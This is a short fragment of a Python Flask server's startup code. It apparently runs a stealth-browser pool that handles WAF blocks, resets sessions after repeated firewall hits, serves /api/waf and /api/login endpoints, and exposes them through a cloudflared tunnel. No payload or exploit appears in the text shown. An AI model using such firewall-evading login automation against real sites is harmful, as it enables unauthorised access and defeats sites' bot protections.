    print(f"  WAF:     session reset after {WAF_HIT_RESET} consecutive hits (env WAF_HIT_RESET)")
    print(f"  Streak:  auto reload after 3 consecutive fails\n")

    if _HAS_BROWSER:
        try:
            loop = _ensure_waf_loop()
            asyncio.run_coroutine_threadsafe(_init_warm_pool(), loop)
            print(f"  \033[96m* Priming warm pool ({WARM_SIZE} pages)...\033[0m", flush=True)
        except Exception as e:
            print(f"  \033[93m* Warm-pool prime failed: {e}\033[0m", flush=True)
    else:
        print(f"  \033[91m* cloakbrowser missing — /api/waf and /api/login will 502 until installed\033[0m")

    if not args.no_tunnel:
        _setup_cloudflared(args.port)

    app.run(host=args.host, port=args.port, debug=False, threaded=True)